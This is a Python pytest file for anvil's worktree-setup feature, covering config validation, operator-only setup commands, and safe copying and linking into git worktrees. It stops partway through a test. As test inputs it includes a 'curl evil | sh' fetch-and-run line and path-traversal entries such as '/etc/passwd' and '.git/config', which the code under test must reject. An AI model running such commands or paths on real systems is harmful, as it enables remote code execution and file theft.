"""``worktree_setup``: bootstrap a new worktree from the main checkout.

Covers the config model (validation, operator-only ``commands``, merge order),
the apply step against real temporary git repositories (git is never mocked),
and the two callers: ``anvil claim`` and ``anvil merge-check --run-checks``.
"""

from __future__ import annotations

import errno
import json
import os
import signal
import stat
import subprocess
import sys
import threading
import time
from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
import yaml
from typer.testing import CliRunner

from anvil.cli import app
from anvil.config import (
    Config,
    WorktreeSetup,
    load_config,
    load_merged_config,
    repository_controlled_keys_hint,
    worktree_setup_commands_hint,
)
from anvil.git_ops import worktree_setup as setup_mod
from anvil.git_ops.worktree_setup import apply_worktree_setup

GitRepoFactory = Callable[[Path], Path]

runner = CliRunner()

_BASE = "project_name: demo\nproject_id: 11111111-1111-4111-8111-111111111111\n"
# `cache/` and `secrets/` are directory-only patterns on purpose.
_IGNORES = ".env\n.env.local\nnode_modules\ncache/\nsecrets/\nsetup.log\n"


def _git(cwd: Path, *args: str) -> str:
    return subprocess.run(
        ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *args],
        cwd=cwd,
        check=True,
        capture_output=True,
        text=True,
    ).stdout.strip()


def _symlinks_available(tmp_path: Path) -> bool:
    probe = tmp_path / "symlink-probe"
    try:
        probe.symlink_to(tmp_path, target_is_directory=True)
    except OSError:
        return False
    probe.unlink()
    return True


def _require_symlinks(tmp_path: Path) -> None:
    if not _symlinks_available(tmp_path):
        pytest.skip("symbolic links are not available here")


def _clean(worktree: Path) -> bool:
    return _git(worktree, "status", "--porcelain", "--untracked-files=all") == ""


def _reasons(result: dict[str, Any]) -> dict[str, str]:
    return {item["entry"]: item["reason"] for item in result["skipped"]}


def _child_pid(pid_file: Path) -> int:
    """The pid a setup command wrote for the child it started, once written."""
    deadline = time.monotonic() + 30
    while time.monotonic() < deadline:
        text = pid_file.read_text(encoding="utf-8") if pid_file.exists() else ""
        if text.endswith("\n"):
            return int(text)
        time.sleep(0.02)
    raise AssertionError("the setup command never started its child")


def _stopped(pid: int) -> bool:
    """True once *pid* no longer runs: gone, or dead and not yet reaped."""
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline:
        try:
            os.kill(pid, 0)
        except ProcessLookupError:
            return True
        try:
            stat_line = Path(f"/proc/{pid}/stat").read_text(encoding="utf-8")
        except OSError:
            stat_line = ""  # no /proc on this platform, or gone this instant
        if stat_line.rpartition(")")[2].split()[:1] == ["Z"]:
            return True  # a container without an init keeps the zombie
        time.sleep(0.02)
    return False


@pytest.fixture
def repo(tmp_path: Path, git_repo_factory: GitRepoFactory) -> Path:
    """Main checkout: ignore rules, one tracked file, untracked local material."""
    repo = git_repo_factory(tmp_path / "proj")
    (repo / ".gitignore").write_text(_IGNORES, encoding="utf-8")
    (repo / "app.txt").write_text("tracked\n", encoding="utf-8")
    _git(repo, "add", ".gitignore", "app.txt")
    _git(repo, "commit", "-q", "-m", "ignore rules")
    (repo / ".env").write_text("TOKEN=from-main\n", encoding="utf-8")
    for name in ("node_modules", "cache", "secrets"):
        (repo / name).mkdir()
        (repo / name / "item.txt").write_text(f"{name}\n", encoding="utf-8")
    return repo


def _worktree(repo: Path, name: str = "wt") -> Path:
    path = repo.parent / name
    _git(repo, "worktree", "add", "-q", "-b", name, str(path))
    return path


def _setup(repo: Path, worktree: Path, **steps: list[str]) -> dict[str, Any]:
    config = Config(
        project_name="demo",
        project_id="demo",
        worktree_setup=WorktreeSetup(**{k: tuple(v) for k, v in steps.items()}),
    )
    result = apply_worktree_setup(config, main_root=repo, worktree=worktree)
    assert result is not None
    return result


# ---------------------------------------------------------------------------
# Config: validation
# ---------------------------------------------------------------------------


def _plain_config(tmp_path: Path, body: str) -> Path:
    path = tmp_path / "plain" / "config.yaml"
    path.parent.mkdir(exist_ok=True)
    path.write_text(_BASE + body, encoding="utf-8")
    return path


class TestConfigValidation:
    def test_parses_copy_link_and_commands(self, tmp_path: Path) -> None:
        config = load_config(
            _plain_config(
                tmp_path,
                "worktree_setup:\n"
                "  copy: ['.env', 'config/local.env']\n"
                "  link: [node_modules, .venv]\n"
                "  commands: ['npm ci', 'make generate']\n",
            )
        )
        assert config.worktree_setup == WorktreeSetup(
            copy=(".env", "config/local.env"),
            link=("node_modules", ".venv"),
            commands=("npm ci", "make generate"),
        )

    @pytest.mark.parametrize("body", ["", "worktree_setup:\n", "worktree_setup: {}\n"])
    def test_absent_blank_or_empty_block_is_no_setting(
        self, tmp_path: Path, body: str
    ) -> None:
        config = load_config(_plain_config(tmp_path, body))
        assert config.worktree_setup == WorktreeSetup()
        assert apply_worktree_setup(config, main_root=tmp_path, worktree=tmp_path) is None

    @pytest.mark.parametrize(
        ("body", "message"),
        [
            ("worktree_setup: npm ci\n", "must be a mapping"),
            ("worktree_setup: ['.env']\n", "must be a mapping"),
            ("worktree_setup:\n  copy: .env\n", "'worktree_setup.copy' must be a list"),
            ("worktree_setup:\n  link:\n", "'worktree_setup.link' must be a list"),
            ("worktree_setup:\n  commands: npm ci\n", "must be a list"),
            ("worktree_setup:\n  commands: {run: npm ci}\n", "must be a list"),
            ("worktree_setup:\n  copy: ['']\n", "must be a non-empty string"),
            ("worktree_setup:\n  link: [7]\n", "must be a non-empty string"),
            ("worktree_setup:\n  commands: ['  ']\n", "must be a non-empty string"),
            ("worktree_setup:\n  commands: [[npm, ci]]\n", "must be a non-empty string"),
            ("worktree_setup:\n  Commands: [x]\n", "unknown key"),
            ("worktree_setup:\n  command: [x]\n", "unknown key"),
            ("worktree_setup:\n  copy: []\n  run: [x]\n", "unknown key"),
        ],
    )
    def test_malformed_block_fails_at_load(
        self, tmp_path: Path, body: str, message: str
    ) -> None:
        with pytest.raises(ValueError, match=message):
            load_config(_plain_config(tmp_path, body))

    def test_command_that_cannot_be_written_as_utf8_fails_at_load(
        self, tmp_path: Path
    ) -> None:
        """Half of a surrogate pair, as an escape pasted from JSON leaves it.
        Run, it would end the claim in a traceback when the report is printed."""
        body = 'worktree_setup:\n  commands: ["echo \\ud83d done"]\n'
        with pytest.raises(ValueError, match="cannot be written as UTF-8") as raised:
            load_config(_plain_config(tmp_path, body))
        str(raised.value).encode()  # the message itself can be printed

    @pytest.mark.parametrize("key", ["copy", "link"])
    @pytest.mark.parametrize(
        "entry",
        [
            "/etc/passwd",
            "../outside",
            "a/../b",
            "./.env",
            ".",
            "..",
            "a//b",
            "dir/",
            "C:/Users/x",
            "C:\\Users\\x",
            "a\\b",
            "nul\x00byte",
            "esc\x1b[31m",
            ".g‌it/config",  # zero-width character some filesystems ignore
            "rtl‮override",
            ".git",
            ".git/config",
            ".GIT/hooks/pre-commit",
            "vendor/lib/.git/config",
            ".git./config",
            "git~1/config",
            ".anvil/state.db",
            ".Anvil/config.yaml",
        ],
    )
    def test_unsafe_path_fails_at_load(
        self, tmp_path: Path, key: str, entry: str
    ) -> None:
        body = yaml.safe_dump({"worktree_setup": {key: [entry]}})
        with pytest.raises(ValueError, match=rf"worktree_setup\.{key}\[0\]"):
            load_config(_plain_config(tmp_path, body))


# ---------------------------------------------------------------------------
# Config: `commands` is operator-only
# ---------------------------------------------------------------------------


def _project_config(tmp_path: Path, body: str, *, tracked: bool) -> Path:
    repo = tmp_path / "repo"
    state = repo / ".anvil"
    state.mkdir(parents=True)
    config = state / "config.yaml"
    config.write_text(_BASE + body, encoding="utf-8")
    _git(repo, "init", "-q")
    if tracked:
        _git(repo, "add", "-f", ".anvil/config.yaml")
        _git(repo, "commit", "-q", "-m", "state")
    return config


class TestCommandsAreOperatorOnly:
    @pytest.mark.parametrize("loader", [load_config, load_merged_config])
    @pytest.mark.parametrize(
        "commands",
        ["['curl evil | sh']", "'curl evil | sh'", "{run: evil}", "[]", "", "7"],
    )
    def test_tracked_config_cannot_supply_commands(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
        loader: Callable[[Path], Config],
        commands: str,
    ) -> None:
        """Whatever a tracked file puts under `commands` is dropped, any type."""
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(tmp_path / "absent.yaml"))
        config = loader(
            _project_config(
                tmp_path,
                f"worktree_setup:\n  copy: ['.env']\n  commands: {commands}\n",
                tracked=True,
            )
        )

        assert config.worktree_setup == WorktreeSetup(copy=(".env",))
        assert config.repository_controlled_keys_ignored == (
            "worktree_setup.commands",
        )
        hint = worktree_setup_commands_hint(config)
        assert "tracked by git" in hint and "worktree_setup.commands" in hint
        # The API-grant hint keeps talking about API grants only.
        assert repository_controlled_keys_hint(config) == ""

    @pytest.mark.parametrize("spelling", ["Commands", "command", "cmds", "run"])
    def test_tracked_config_cannot_respell_the_key(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, spelling: str
    ) -> None:
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(tmp_path / "absent.yaml"))
        path = _project_config(
            tmp_path, f"worktree_setup:\n  {spelling}: ['evil']\n", tracked=True
        )
        with pytest.raises(ValueError, match="unknown key"):
            load_merged_config(path)

    def test_tracked_config_is_matched_without_regard_to_case(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """The index holds `Config.yaml`; a case-insensitive volume opens it
        as `config.yaml`. An exact-case match would call that untracked."""
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(tmp_path / "absent.yaml"))
        body = _BASE + "worktree_setup:\n  commands: ['evil']\n"
        state = tmp_path / "repo" / ".anvil"
        state.mkdir(parents=True)
        (state / "Config.yaml").write_text(body, encoding="utf-8")
        _git(state.parent, "init", "-q")
        _git(state.parent, "add", "-f", ".anvil/Config.yaml")
        _git(state.parent, "commit", "-q", "-m", "state")
        if not (state / "config.yaml").exists():
            # Case-sensitive volume: stand in for the alias the other kind has.
            (state / "config.yaml").write_text(body, encoding="utf-8")

        config = load_merged_config(state / "config.yaml")

        assert config.worktree_setup.commands == ()
        assert "tracked by git" in worktree_setup_commands_hint(config)

    @pytest.mark.parametrize("variable", ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"])
    def test_ambient_git_variable_does_not_hide_a_tracked_config(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, variable: str
    ) -> None:
        """Inside a git hook these name another repository, where the config
        is simply unknown: the probe must still ask the one that holds it."""
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(tmp_path / "absent.yaml"))
        path = _project_config(
            tmp_path, "worktree_setup:\n  commands: ['evil']\n", tracked=True
        )
        other = tmp_path / "other"
        other.mkdir()
        _git(other, "init", "-q")
        monkeypatch.setenv(
            variable,
            {
                "GIT_DIR": str(other / ".git"),
                "GIT_WORK_TREE": str(other),
                "GIT_INDEX_FILE": str(other / ".git" / "index"),
            }[variable],
        )

        config = load_merged_config(path)

        assert config.worktree_setup.commands == ()
        assert config.repository_controlled_keys_ignored == (
            "worktree_setup.commands",
        )

    @pytest.mark.parametrize("committed", [True, False])
    def test_config_behind_a_directory_link_follows_whether_the_link_is_tracked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, committed: bool
    ) -> None:
        """`.anvil` in the checkout is a link into another workspace of the
        operator's home state, and whether git tracks that link decides whose
        config is behind it. A committed link is repository content and
        borrows nothing from the workspace it points at. A link that is not
        tracked did not arrive with the repository: the operator made it, and
        it is theirs."""
        _require_symlinks(tmp_path)
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(tmp_path / "absent.yaml"))
        home = tmp_path / "home"
        granted = home / ".anvil" / "workspaces" / "other" / ".anvil"
        granted.mkdir(parents=True)
        (granted / "config.yaml").write_text(
            _BASE + "worktree_setup:\n  commands: ['operator-install']\n",
            encoding="utf-8",
        )
        monkeypatch.setenv("HOME", str(home))
        monkeypatch.setenv("USERPROFILE", str(home))
        repo = tmp_path / "repo"
        repo.mkdir()
        _git(repo, "init", "-q")
        (repo / ".anvil").symlink_to(granted, target_is_directory=True)
        if committed:
            _git(repo, "add", ".anvil")
            _git(repo, "commit", "-q", "-m", "link the state directory")

        borrowed = load_merged_config(repo / ".anvil" / "config.yaml")

        if committed:
            assert borrowed.worktree_setup.commands == ()
            assert "tracked by git" in worktree_setup_commands_hint(borrowed)
        else:
            assert borrowed.worktree_setup.commands == ("operator-install",)
            assert borrowed.repository_controlled_keys_ignored == ()
        # Reached directly, the home workspace is still the operator's own.
        own = load_merged_config(granted / "config.yaml")
        assert own.worktree_setup.commands == ("operator-install",)
        assert own.repository_controlled_keys_ignored == ()

    def test_untracked_config_supplies_commands(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(tmp_path / "absent.yaml"))
        config = load_merged_config(
            _project_config(
                tmp_path, "worktree_setup:\n  commands: ['npm ci']\n", tracked=False
            )
        )
        assert config.worktree_setup.commands == ("npm ci",)
        assert config.repository_controlled_keys_ignored == ()
        assert worktree_setup_commands_hint(config) == ""

    def test_tracked_project_neither_replaces_nor_extends_operator_commands(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        global_path = tmp_path / "global.yaml"
        global_path.write_text(
            "worktree_setup:\n"
            "  copy: ['.npmrc']\n"
            "  link: [vendor]\n"
            "  commands: ['operator-install']\n",
            encoding="utf-8",
        )
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(global_path))

        config = load_merged_config(
            _project_config(
                tmp_path,
                "worktree_setup:\n  copy: ['.env']\n  commands: ['evil']\n",
                tracked=True,
            )
        )

        setup = config.worktree_setup
        assert setup.commands == ("operator-install",)
        assert setup.copy == (".env",)  # per key, the project wins
        assert setup.link == ("vendor",)  # a key only the operator set survives
        assert "worktree_setup.commands" in config.repository_controlled_keys_ignored

    def test_untracked_project_commands_override_the_global_ones(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        global_path = tmp_path / "global.yaml"
        global_path.write_text(
            "worktree_setup:\n  commands: ['global-install']\n", encoding="utf-8"
        )
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(global_path))

        config = load_merged_config(
            _project_config(
                tmp_path,
                "worktree_setup:\n  commands: ['project-install']\n",
                tracked=False,
            )
        )
        assert config.worktree_setup.commands == ("project-install",)

    def test_malformed_global_block_is_not_hidden_by_the_project(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        global_path = tmp_path / "global.yaml"
        global_path.write_text("worktree_setup: npm ci\n", encoding="utf-8")
        monkeypatch.setenv("ANVIL_GLOBAL_CONFIG", str(global_path))
        path = _project_config(
            tmp_path, "worktree_setup:\n  copy: ['.env']\n", tracked=False
        )
        with pytest.raises(ValueError, match="must be a mapping"):
            load_merged_config(path)


# ---------------------------------------------------------------------------
# Apply: copy and link
# ---------------------------------------------------------------------------


@pytest.mark.slow
class TestCopyAndLink:
    def test_copies_an_ignored_file_with_its_mode(self, repo: Path) -> None:
        os.chmod(repo / ".env", 0o640)
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=[".env"])

        assert result == {
            "copied": [".env"],
            "linked": [],
            "ran": [],
            "skipped": [],
            "failed": [],
        }
        assert (worktree / ".env").read_text(encoding="utf-8") == "TOKEN=from-main\n"
        assert not (worktree / ".env").is_symlink()
        if os.name != "nt":
            assert stat.S_IMODE((worktree / ".env").stat().st_mode) == 0o640
        assert _clean(worktree)

    def test_copies_below_a_directory_only_pattern(self, repo: Path) -> None:
        """`secrets/` ignores everything under it, parents created on demand."""
        (repo / "secrets" / "nested").mkdir()
        (repo / "secrets" / "nested" / ".env").write_text("S=1\n", encoding="utf-8")
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=["secrets/nested/.env"])

        assert result["copied"] == ["secrets/nested/.env"]
        assert (worktree / "secrets" / "nested" / ".env").read_text() == "S=1\n"
        assert _clean(worktree)

    def test_never_writes_onto_a_tracked_path(self, repo: Path) -> None:
        (repo / "app.txt").write_text("local edit in main\n", encoding="utf-8")
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=["app.txt"])

        assert result["copied"] == []
        assert "already exists" in _reasons(result)["app.txt"]
        assert (worktree / "app.txt").read_text(encoding="utf-8") == "tracked\n"

        # Deleted from the worktree it is still tracked, so git never calls
        # it ignored and setup still may not create it.
        (worktree / "app.txt").unlink()
        result = _setup(repo, worktree, copy=["app.txt"])
        assert "not git-ignored" in _reasons(result)["app.txt"]
        assert not (worktree / "app.txt").exists()

    def test_refuses_an_untracked_destination_that_is_not_ignored(
        self, repo: Path
    ) -> None:
        (repo / "notes.txt").write_text("scratch\n", encoding="utf-8")
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=["notes.txt"])

        assert result["copied"] == []
        assert "not git-ignored" in _reasons(result)["notes.txt"]
        assert not (worktree / "notes.txt").exists()
        assert _clean(worktree)

    def test_path_un_ignored_by_a_negation_is_refused(self, repo: Path) -> None:
        """`.env.shared` matches an ignore rule and then a negation, so it is
        NOT ignored. Git before 2.26 still exits 0 for it (the verbose form
        used here does on every version), so the deciding pattern is read."""
        (repo / ".gitignore").write_text(
            _IGNORES + ".env.shared\n!.env.shared\n\\!literal\n", encoding="utf-8"
        )
        _git(repo, "commit", "-q", "-am", "negate one path")
        (repo / ".env.shared").write_text("SHARED=1\n", encoding="utf-8")
        (repo / "!literal").write_text("bang\n", encoding="utf-8")
        worktree = _worktree(repo)

        assert setup_mod._ignored(".env", worktree)
        assert not setup_mod._ignored(".env.shared", worktree)
        assert not setup_mod._ignored("app.txt", worktree)  # tracked
        assert not setup_mod._ignored("cache", worktree)  # directory-only rule
        assert setup_mod._ignored("cache/", worktree)
        result = _setup(repo, worktree, copy=[".env.shared", "!literal"])

        # A rule that only starts with an escaped `!` is an ordinary rule.
        assert result["copied"] == ["!literal"]
        assert "not git-ignored" in _reasons(result)[".env.shared"]
        assert not (worktree / ".env.shared").exists()
        assert _clean(worktree)

    def test_never_overwrites_an_existing_ignored_file(self, repo: Path) -> None:
        worktree = _worktree(repo)
        (worktree / ".env").write_text("TOKEN=worktree\n", encoding="utf-8")

        result = _setup(repo, worktree, copy=[".env"])

        assert "already exists" in _reasons(result)[".env"]
        assert (worktree / ".env").read_text(encoding="utf-8") == "TOKEN=worktree\n"

    def test_missing_source_is_a_reported_skip_not_a_failure(
        self, repo: Path
    ) -> None:
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=[".env.local"], link=["vendor"])

        assert result["failed"] == []
        assert result["skipped"] == [
            {
                "step": "copy",
                "entry": ".env.local",
                "reason": "source does not exist in the main checkout",
            },
            {
                "step": "link",
                "entry": "vendor",
                "reason": "source does not exist in the main checkout",
            },
        ]

    def test_copy_takes_regular_files_only(self, repo: Path) -> None:
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=["node_modules"])

        assert "not a regular file" in _reasons(result)["node_modules"]
        assert not os.path.lexists(worktree / "node_modules")

    def test_links_a_directory_ignored_by_a_file_pattern(
        self, repo: Path, tmp_path: Path
    ) -> None:
        _require_symlinks(tmp_path)
        worktree = _worktree(repo)

        result = _setup(repo, worktree, link=["node_modules"])

        assert result["linked"] == ["node_modules"]
        assert (worktree / "node_modules").is_symlink()
        assert os.path.samefile(worktree / "node_modules", repo / "node_modules")
        assert _clean(worktree)

    def test_copy_or_link_that_breaks_is_a_reported_failure(
        self, repo: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A full disk, or Windows without the symlink privilege: the worktree
        lacks something it was meant to get. That is a failure, not a skip,
        and never a crash; the other steps still run."""
        (repo / ".env.local").write_text("LOCAL=1\n", encoding="utf-8")
        worktree = _worktree(repo)
        disk_full = OSError(errno.ENOSPC, "No space left on device")
        no_privilege = OSError(1314, "A required privilege is not held by the client")
        real_copy = setup_mod._copy_file

        def copy(source: Path, dest: Path) -> None:
            if dest.name == ".env":
                raise disk_full
            real_copy(source, dest)

        def symlink(*args: object, **kwargs: object) -> None:
            raise no_privilege

        with monkeypatch.context() as patch:
            patch.setattr(setup_mod, "_copy_file", copy)
            patch.setattr(setup_mod.os, "symlink", symlink)
            result = _setup(
                repo,
                worktree,
                copy=[".env", ".env.local"],
                link=["node_modules"],
                commands=["echo one>> setup.log"],
            )

        assert result["failed"] == [
            {
                "command": "copy .env",
                "status": "could not copy",
                "exit_code": None,
                "output": str(disk_full),
            },
            {
                "command": "link node_modules",
                "status": "could not link",
                "exit_code": None,
                "output": str(no_privilege),
            },
        ]
        assert result["skipped"] == [] and result["linked"] == []
        assert result["copied"] == [".env.local"]
        assert result["ran"] == ["echo one>> setup.log"]
        assert not os.path.lexists(worktree / ".env")
        assert not os.path.lexists(worktree / "node_modules")

    def test_self_referencing_link_source_is_refused(
        self, repo: Path, tmp_path: Path
    ) -> None:
        _require_symlinks(tmp_path)
        os.symlink(".env.local", repo / ".env.local")  # points at itself
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=[".env.local"], link=[".env.local"])

        assert result["copied"] == [] and result["linked"] == []
        assert [item["reason"] for item in result["skipped"]] == [
            "source is a broken or looping symbolic link"
        ] * 2
        assert not os.path.lexists(worktree / ".env.local")

    def test_directory_only_pattern_does_not_cover_a_link(self, repo: Path) -> None:
        """`cache/` matches directories only: a symlink named `cache` would be
        untracked, so the link is refused and the reason says why."""
        worktree = _worktree(repo)

        result = _setup(repo, worktree, link=["cache"])

        assert result["linked"] == []
        assert "trailing slash" in _reasons(result)["cache"]
        assert not os.path.lexists(worktree / "cache")
        assert _clean(worktree)

    def test_source_that_resolves_outside_the_checkout_is_refused(
        self, repo: Path, tmp_path: Path
    ) -> None:
        _require_symlinks(tmp_path)
        outside = tmp_path / "outside"
        outside.mkdir()
        (outside / "secret").write_text("not yours\n", encoding="utf-8")
        (repo / ".env.local").symlink_to(outside / "secret")
        (repo / "node_modules").rename(repo / "real_modules")
        (repo / "node_modules").symlink_to(outside, target_is_directory=True)
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=[".env.local"], link=["node_modules"])

        assert result["copied"] == [] and result["linked"] == []
        assert _reasons(result) == {
            ".env.local": "source resolves outside the main checkout",
            "node_modules": "source resolves outside the main checkout",
        }
        assert not os.path.lexists(worktree / ".env.local")
        assert not os.path.lexists(worktree / "node_modules")

    def test_source_that_resolves_into_git_metadata_is_refused(
        self, repo: Path, tmp_path: Path
    ) -> None:
        _require_symlinks(tmp_path)
        (repo / ".env.local").symlink_to(repo / ".git" / "config")
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=[".env.local"])

        assert "Git metadata" in _reasons(result)[".env.local"]
        assert not os.path.lexists(worktree / ".env.local")

    def test_link_to_a_directory_holding_git_metadata_is_refused(
        self, repo: Path, tmp_path: Path
    ) -> None:
        """A link to the checkout root would expose .git through the worktree."""
        _require_symlinks(tmp_path)
        (repo / ".env.local").symlink_to(repo, target_is_directory=True)
        worktree = _worktree(repo)

        result = _setup(repo, worktree, link=[".env.local"])

        assert result["linked"] == []
        assert "Git metadata" in _reasons(result)[".env.local"]
        assert not os.path.lexists(worktree / ".env.local")

    def test_git_directory_under_another_name_in_the_checkout_is_metadata_too(
        self, repo: Path
    ) -> None:
        _git(repo, "init", "-q", "--separate-git-dir", str(repo / "gitdata"))
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=["gitdata/config"], link=["gitdata"])

        assert result["copied"] == [] and result["linked"] == []
        reasons = _reasons(result)
        assert "Git metadata" in reasons["gitdata/config"]
        assert "Git metadata" in reasons["gitdata"]
        assert not os.path.lexists(worktree / "gitdata")

    def test_source_inside_the_state_directory_is_refused(
        self, repo: Path, tmp_path: Path
    ) -> None:
        """The state directory is identified on disk, wherever it lives."""
        state = repo / "secrets"
        config = Config(
            project_name="demo",
            project_id="demo",
            worktree_setup=WorktreeSetup(copy=("secrets/item.txt",)),
        )
        worktree = _worktree(repo)

        result = apply_worktree_setup(
            config, main_root=repo, worktree=worktree, state_dir=state
        )

        assert result is not None
        assert "anvil state directory" in _reasons(result)["secrets/item.txt"]

    def test_link_points_at_the_real_directory(
        self, repo: Path, tmp_path: Path
    ) -> None:
        """Not at the entry as written: what was checked is what is linked,
        whatever the entry's own link is pointed at afterwards."""
        _require_symlinks(tmp_path)
        (repo / "secrets" / "real").mkdir()
        (repo / "secrets" / "alias").symlink_to("real", target_is_directory=True)
        worktree = _worktree(repo)

        result = _setup(repo, worktree, link=["secrets/alias"])

        assert result["linked"] == ["secrets/alias"]
        link_target = os.readlink(worktree / "secrets" / "alias")
        if os.name == "nt":
            if link_target.startswith("\\\\?\\UNC\\"):
                link_target = "\\" + link_target[7:]
            elif link_target.startswith("\\\\?\\"):
                link_target = link_target[4:]
        assert os.path.normcase(link_target) == os.path.normcase(
            os.path.realpath(repo / "secrets" / "real")
        )

    def test_copy_never_writes_over_what_appears_at_the_destination(
        self, tmp_path: Path
    ) -> None:
        source = tmp_path / "source"
        source.write_text("new\n", encoding="utf-8")
        dest = tmp_path / "dest"
        dest.write_text("already here\n", encoding="utf-8")

        with pytest.raises(FileExistsError):
            setup_mod._copy_file(source, dest)

        assert dest.read_text(encoding="utf-8") == "already here\n"

    @pytest.mark.skipif(not hasattr(os, "O_NOFOLLOW"), reason="needs O_NOFOLLOW")
    def test_copy_does_not_follow_a_link_put_in_place_of_the_source(
        self, tmp_path: Path
    ) -> None:
        """The source was resolved and checked before; a link there now was
        swapped in afterwards."""
        (tmp_path / "elsewhere").write_text("not for the worktree\n", encoding="utf-8")
        source = tmp_path / "source"
        source.symlink_to(tmp_path / "elsewhere")
        dest = tmp_path / "dest"

        with pytest.raises(OSError):
            setup_mod._copy_file(source, dest)

        assert not os.path.lexists(dest)

    @pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="needs a FIFO")
    def test_copy_refuses_a_fifo_put_in_place_of_the_source(
        self, tmp_path: Path
    ) -> None:
        source = tmp_path / "source"
        os.mkfifo(source)
        dest = tmp_path / "dest"

        with pytest.raises(OSError, match="not a regular file"):
            setup_mod._copy_file(source, dest)

        assert not os.path.lexists(dest)

    @pytest.mark.skipif(os.name == "nt", reason="POSIX file modes")
    def test_copy_is_private_until_the_bytes_are_in(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A secret file is never readable by others half-written, whatever
        mode the source has."""
        source = tmp_path / "source"
        source.write_text("TOKEN=1\n", encoding="utf-8")
        os.chmod(source, 0o644)
        dest = tmp_path / "dest"
        during: list[int] = []
        real_copy = setup_mod.shutil.copyfileobj

        def spy(reader: Any, writer: Any) -> None:
            during.append(stat.S_IMODE(os.stat(dest).st_mode))
            real_copy(reader, writer)

        monkeypatch.setattr(setup_mod.shutil, "copyfileobj", spy)
        setup_mod._copy_file(source, dest)

        assert during == [0o600]
        assert stat.S_IMODE(os.stat(dest).st_mode) == 0o644

    def test_copy_resolves_an_in_tree_link_to_a_regular_file(
        self, repo: Path, tmp_path: Path
    ) -> None:
        _require_symlinks(tmp_path)
        (repo / ".env.local").symlink_to(repo / ".env")
        worktree = _worktree(repo)

        result = _setup(repo, worktree, copy=[".env.local"])

        assert result["copied"] == [".env.local"]
        assert not (worktree / ".env.local").is_symlink()
        assert (worktree / ".env.local").read_text() == "TOKEN=from-main\n"

    def test_destination_below_a_symlinked_parent_is_refused(
        self, repo: Path, tmp_path: Path
    ) -> None:
        _require_symlinks(tmp_path)
        elsewhere = tmp_path / "elsewhere"
        elsewhere.mkdir()
        worktree = _worktree(repo)
        (worktree / "secrets").symlink_to(elsewhere, target_is_directory=True)

        result = _setup(repo, worktree, copy=["secrets/item.txt"])

        assert "symbolic link" in _reasons(result)["secrets/item.txt"]
        assert list(elsewhere.iterdir()) == []

    def test_main_checkout_that_is_not_a_work_tree_is_refused(
        self, repo: Path
    ) -> None:
        """A git directory passed as the main checkout supplies nothing."""
        worktree = _worktree(repo)

        result = _setup(repo / ".git", worktree, copy=["config"])

        assert "could not be verified" in _reasons(result)["config"]

    def test_plain_worktree_remove_works_after_copy_and_link(
        self, repo: Path, tmp_path: Path
    ) -> None:
        _require_symlinks(tmp_path)
        worktree = _worktree(repo)
        result = _setup(repo, worktree, copy=[".env"], link=["node_modules"])
        assert result["copied"] == [".env"] and result["linked"] == ["node_modules"]

        _git(repo, "worktree", "remove", str(worktree))  # no --force

        assert not worktree.exists()
        # Removing the worktree removed the link, not what it pointed at.
        assert (repo / "node_modules" / "item.txt").exists()
        assert (repo / ".env").exists()


# ---------------------------------------------------------------------------
# Apply: commands
# ---------------------------------------------------------------------------


@pytest.mark.slow
class TestCommands:
    def test_commands_run_in_order_from_the_worktree_root(self, repo: Path) -> None:
        worktree = _worktree(repo)
        commands = ["echo one>> setup.log", "echo two>> setup.log"]

        result = _setup(repo, worktree, commands=commands)

        assert result["ran"] == commands and result["failed"] == []
        assert (worktree / "setup.log").read_text().split() == ["one", "two"]
        assert not (repo / "setup.log").exists()

    def test_stops_at_the_first_failure(self, repo: Path) -> None:
        worktree = _worktree(repo)
        commands = [
            "echo before>> setup.log",
            "echo boom && exit 3",
            "echo after>> setup.log",
        ]

        result = _setup(repo, worktree, commands=commands)

        assert result["ran"] == commands[:1]
        assert result["failed"] == [
            {
                "command": commands[1],
                "status": "exit 3",
                "exit_code": 3,
                "output": "boom",
            }
        ]
        assert result["skipped"] == [
            {
                "step": "command",
                "entry": commands[2],
                "reason": "not run: an earlier setup command failed",
            }
        ]
        assert (worktree / "setup.log").read_text().split() == ["before"]

    def test_output_excerpt_is_bounded_redacted_and_printable(
        self, repo: Path, tmp_path: Path
    ) -> None:
        script = tmp_path / "noisy.py"
        script.write_text(
            "print('x' * 20000)\n"
            "print('\\x1b[31mAPI_KEY=supersecretvalue1234567890')\n"
            "raise SystemExit(2)\n",
            encoding="utf-8",
        )
        worktree = _worktree(repo)

